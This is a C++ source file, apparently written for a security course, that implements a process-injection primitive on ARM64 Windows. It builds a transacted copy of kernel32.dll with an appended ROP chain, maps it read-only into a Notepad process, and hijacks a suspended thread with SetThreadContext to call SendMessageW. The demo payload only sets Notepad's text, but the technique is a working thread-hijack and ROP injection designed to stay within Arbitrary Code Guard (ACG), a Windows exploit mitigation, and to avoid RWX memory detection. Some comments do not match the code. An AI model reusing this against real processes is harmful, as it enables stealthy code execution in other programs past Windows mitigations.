#define _CRT_SECURE_NO_WARNINGS // Disable scanf deprecation warning
// Author: Xavier Hutchinson
// Rope-Inspired Injection Primitive Test on ARM64 Windows
// This C++ file implements a benign version of Rope's injection primitive for the assignment experiment.
// Pivoted to changing Notepad window caption using SendMessageW(WM_SETTEXT on main hWnd).
// Creates a transacted DLL (TxF) from a signed Microsoft DLL (kernel32.dll), embeds ROP chain and text as data.
 // Chain uses pivot gadget to call SendMessageW without clobbering X0-X3 (params set in CONTEXT).
// For test: Changes caption to "Hello from ROP!" (benign, no harm).
// Prompts for PID at runtime, offers restart without quitting.
 // Deletes existing TxF file on restart to avoid 'file in use' error (32).
// Uses EnumWindows to find Notepad hWnd (title may vary), verifies PID.
// Compile as ARM64 in Visual Studio 2022+ (Desktop Development workload).
// Run as admin; enable ACG for notepad via Settings > Windows Security > Exploit Protection.
// Verify no RWX in Process Explorer, caption changes, no ACG faults in Event Logs.

#include <windows.h>
#include <ktmw32.h>  // For Transactional NTFS (TxF)
#include <tlhelp32.h> // For snapshot/thread enum
#include <winternl.h> // For NT APIs (POBJECT_ATTRIBUTES, NTSTATUS, etc.)
#include <stdio.h>   // For printf, scanf
#include <wchar.h>   // For wchar_t strings

// Fallback definitions if winternl.h not resolving (rare)
#ifndef _WINTERNL_
typedef LONG NTSTATUS;
typedef struct _OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    UNICODE_STRING* ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} OBJECT_ATTRIBUTES, * POBJECT_ATTRIBUTES;
typedef struct _LARGE_INTEGER {
    LONGLONG QuadPart;
} LARGE_INTEGER, * PLARGE_INTEGER;
#endif

// Define SECTION_INHERIT enum for NtMapViewOfSection
typedef enum _SECTION_INHERIT {
    ViewShare = 1,
    ViewUnmap = 2
} SECTION_INHERIT;

// Dynamic load Nt functions from ntdll.dll to avoid link errors
typedef NTSTATUS(NTAPI* pNtCreateSection)(PHANDLE SectionHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes, PLARGE_INTEGER MaximumSize, ULONG SectionPageProtection, ULONG AllocationAttributes, HANDLE FileHandle);
typedef NTSTATUS(NTAPI* pNtMapViewOfSection)(HANDLE SectionHandle, HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits, SIZE_T CommitSize, PLARGE_INTEGER SectionOffset, PSIZE_T ViewSize, SECTION_INHERIT InheritDisposition, ULONG AllocationType, ULONG Win32Protect);
typedef NTSTATUS(NTAPI* pNtContinue)(PCONTEXT Context, BOOLEAN RaiseAlert);

// Struct for EnumWindows callback params (to avoid stack corruption)
struct EnumParams {
    DWORD targetPid;
    HWND* hNotepadPtr;
};

// Helper to get first thread ID from process
DWORD GetFirstThreadId(DWORD pid) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;

    THREADENTRY32 te = { sizeof(te) };
    if (Thread32First(hSnapshot, &te)) {
        do {
            if (te.th32OwnerProcessID == pid) {
                CloseHandle(hSnapshot);
                return te.th32ThreadID;
            }
        } while (Thread32Next(hSnapshot, &te));
    }
    CloseHandle(hSnapshot);
    return 0;
}

// Callback for EnumWindows to find Notepad hWnd by class and PID
BOOL CALLBACK EnumWindowCallback(HWND hWnd, LPARAM lParam) {
    EnumParams* p = (EnumParams*)lParam;
    wchar_t className[256];
    GetClassName(hWnd, className, 256);
    DWORD windowPid;
    GetWindowThreadProcessId(hWnd, &windowPid);
    if (wcscmp(className, L"Notepad") == 0 && windowPid == p->targetPid) {
        *(p->hNotepadPtr) = hWnd;
        return FALSE;  // Stop enum
    }
    return TRUE;
}

// Function to perform the injection (called in loop)
BOOL PerformInjection(DWORD victimPid, ULONGLONG pivot_addr, pNtCreateSection NtCreateSection, pNtMapViewOfSection NtMapViewOfSection, pNtContinue NtContinue) {
    // Delete existing TxF file to avoid 'file in use' error (32)
    DeleteFile(L"C:\\Temp\\dll_txf.dll");

    // Step 1: Create transaction for TxF
    HANDLE hTrans = CreateTransaction(NULL, 0, 0, 0, 0, 0, NULL);
    if (hTrans == INVALID_HANDLE_VALUE) {
        printf("CreateTransaction failed: %d\n", GetLastError());
        return FALSE;
    }

    // Step 2: Create transacted file from signed DLL (kernel32.dll)
    HANDLE hFile = CreateFileTransacted(L"C:\\Temp\\dll_txf.dll", GENERIC_READ | GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL, hTrans, NULL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("CreateFileTransacted failed: %d\n", GetLastError());
        return FALSE;
    }

    // Copy signed DLL content (simplified: read from kernel32.dll)
    HANDLE hSource = CreateFile(L"C:\\Windows\\System32\\kernel32.dll", GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hSource == INVALID_HANDLE_VALUE) {
        printf("Open source DLL failed: %d\n", GetLastError());
        return FALSE;
    }

    DWORD size = GetFileSize(hSource, NULL);
    BYTE* buffer = new BYTE[size];
    DWORD bytesRead;
    ReadFile(hSource, buffer, size, &bytesRead, NULL);
    DWORD bytesWritten;
    WriteFile(hFile, buffer, size, &bytesWritten, NULL);
    delete[] buffer;
    CloseHandle(hSource);

    // Step 3: Embed text and ROP chain as data
    // Text for injection
    wchar_t text[] = L"Hello from ROP!";
    WriteFile(hFile, text, sizeof(text), &bytesWritten, NULL);
    ULONGLONG text_offset = size;  // Text starts after DLL content

    // Get SendMessageW addr
    HMODULE hUser32 = LoadLibrary(L"user32.dll");
    ULONGLONG sendmsg_addr = (ULONGLONG)GetProcAddress(hUser32, "SendMessageW");

    // Simplified chain: Pivot gadget (pops x30 = SendMessageW addr); X0-X3 set in CONTEXT (not clobbered by gadget)
    ULONGLONG rop_chain[] = {
        0xDEADBEEF, 0xDEADBEEF,  // Junk for pivot add #0x10
        0xCAFE0000,               // Junk for x29
        sendmsg_addr              // Pop to x30 for ret to SendMessageW
    };
    WriteFile(hFile, rop_chain, sizeof(rop_chain), &bytesWritten, NULL);
    ULONGLONG chain_offset = size + sizeof(text);  // Chain starts after text

    CloseHandle(hFile);
    CommitTransaction(hTrans);
    CloseHandle(hTrans);
    printf("TxF DLL created at C:\\Temp\\dll_txf.dll\n");

    // Step 4: Re-open TxF for section
    hFile = CreateFile(L"C:\\Temp\\dll_txf.dll", GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("Re-open TxF failed: %d\n", GetLastError());
        return FALSE;
    }

    // Step 5: Create read-only section from TxF
    HANDLE hSection = NULL;
    NTSTATUS status = NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_COMMIT, hFile);
    if (status != 0) {
        printf("NtCreateSection failed: 0x%lx\n", status);
        return FALSE;
    }

    // Step 6: Open victim process
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, victimPid);
    if (hProcess == NULL) {
        printf("OpenProcess failed: %d\n", GetLastError());
        return FALSE;
    }

    // Step 7: Map view in victim (read-only, ACG-compliant)
    PVOID baseAddr = NULL;
    SIZE_T viewSize = 0;
    status = NtMapViewOfSection(hSection, hProcess, &baseAddr, 0, 0, NULL, &viewSize, ViewUnmap, 0, PAGE_READONLY);
    if (status != 0) {
        printf("NtMapViewOfSection failed: 0x%lx\n", status);
        return FALSE;
    }
    ULONGLONG text_addr = (ULONGLONG)baseAddr + text_offset;  // Text location in victim memory
    ULONGLONG chain_addr = (ULONGLONG)baseAddr + chain_offset;  // Chain location in victim memory
    printf("Mapped at %p in victim, text at %p, chain at %p\n", baseAddr, (PVOID)text_addr, (PVOID)chain_addr);

    // Step 8: Get Notepad edit control hWnd (use EnumWindows for reliable top-level find)
    HWND hNotepad = NULL;
    EnumParams params = { victimPid, &hNotepad };
    EnumWindows(EnumWindowCallback, (LPARAM)&params);
    if (!hNotepad) {
        printf("Find Notepad window failed. Confirm Notepad is open and PID matches.\n");
        return FALSE;
    }
    wchar_t title[256];
    GetWindowText(hNotepad, title, 256);
    printf("Found Notepad window with title: %ws\n", title);

    HWND hEdit = FindWindowEx(hNotepad, NULL, L"RichEditD2DPT", NULL);
    if (!hEdit) {
        printf("Find RichEditD2DPT failed. Using fallback GetWindow(GW_CHILD).\n");
        hEdit = GetWindow(hNotepad, GW_CHILD);
        if (!hEdit) {
            printf("Fallback failed. Use Spy++ to confirm child class.\n");
            return FALSE;
        }
    }
    printf("Found edit control hWnd: %p\n", hEdit);

    // Step 9: Hijack first thread in victim
    DWORD threadId = GetFirstThreadId(victimPid);
    HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, threadId);
    if (hThread == NULL) {
        printf("OpenThread failed: %d\n", GetLastError());
        return FALSE;
    }

    SuspendThread(hThread);
    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(hThread, &ctx);

    // Step 10: Update CONTEXT for hijack (pivot to chain)
    ctx.Sp = chain_addr - 0x10;  // Adjust for pivot add #0x10
    ctx.Pc = pivot_addr;  // Pivot gadget address
    // Set params for SendMessageW (gadget doesn't clobber x0-x3)
    ctx.X0 = (ULONGLONG)hEdit;  // hWnd = hEdit
    ctx.X1 = WM_SETTEXT;  // uMsg = 0xC
    ctx.X2 = 0;  // wParam = 0
    ctx.X3 = text_addr;  // lParam = text ptr

    SetThreadContext(hThread, &ctx);
    ResumeThread(hThread);

    printf("Thread hijacked. Check Notepad text area for 'Hello from ROP!'\n");

    // Cleanup
    CloseHandle(hThread);
    CloseHandle(hProcess);
    CloseHandle(hSection);
    CloseHandle(hFile);

    return TRUE;
}

int main() {
    ULONGLONG pivot_addr = 0x180133814;  // REPLACE WITH ACTUAL FROM SCRIPT
    char choice = 'y';
    while (choice == 'y' || choice == 'Y') {
        DWORD victimPid;
        printf("Enter Notepad PID (from Task Manager): ");
        scanf("%u", &victimPid);

        // Load ntdll functions here (moved outside loop for efficiency)
        HMODULE hNtdll = LoadLibrary(L"ntdll.dll");
        if (hNtdll == NULL) {
            printf("Load ntdll failed: %d\n", GetLastError());
            return 1;
        }
        pNtCreateSection NtCreateSection = (pNtCreateSection)GetProcAddress(hNtdll, "NtCreateSection");
        pNtMapViewOfSection NtMapViewOfSection = (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
        pNtContinue NtContinue = (pNtContinue)GetProcAddress(hNtdll, "NtContinue");
        if (!NtCreateSection || !NtMapViewOfSection || !NtContinue) {
            printf("GetProcAddress failed: %d\n", GetLastError());
            return 1;
        }

        if (PerformInjection(victimPid, pivot_addr, NtCreateSection, NtMapViewOfSection, NtContinue)) {
            printf("Injection complete. Restart? (y/n): ");
        }
        else {
            printf("Injection failed. Restart? (y/n): ");
        }
        scanf(" %c", &choice);
    }
    printf("Exiting.\n");
    return 0;
}